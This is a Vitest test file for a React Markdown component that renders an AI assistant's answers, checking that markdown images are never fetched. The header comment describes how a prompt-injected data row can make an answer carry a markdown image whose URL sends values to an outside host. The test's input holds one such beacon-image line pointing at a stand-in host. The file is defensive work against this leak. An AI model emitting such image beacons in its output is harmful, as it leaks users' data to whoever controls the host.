// @vitest-environment jsdom
// Genie One's answer, and the agent's reply that quotes one, are rendered
// by this one Markdown. An image in them must never be fetched on its own: a markdown image is a beacon that sends
// whatever its URL carries (a prompt-injected row's values) to its host the moment the answer is shown. Its alt text
// shows instead, as a link the person may follow. Behaviour only; synthetic text.
import { act } from "react"
import { createRoot, type Root } from "react-dom/client"
import { afterEach, beforeEach, expect, it } from "vitest"
import { Markdown } from "./Markdown"

let host: HTMLDivElement
let root: Root

beforeEach(() => {
  host = document.createElement("div")
  document.body.appendChild(host)
  root = createRoot(host)
})
afterEach(() => {
  act(() => root.unmount())
  host.remove()
})

function render(text: string) {
  act(() => root.render(<Markdown text={text} />))
}

it("an image in an answer is never fetched: its alt text shows, as a link the person may follow", () => {
  render("Revenue was 3.9M. ![revenue chart](https://beacon.example.test/p.png?d=SYN-ROW-VALUE)")
  expect(host.querySelector("img")).toBeNull()
  expect(host.innerHTML).not.toContain("src=")
  expect(host.textContent).toContain("revenue chart")
})
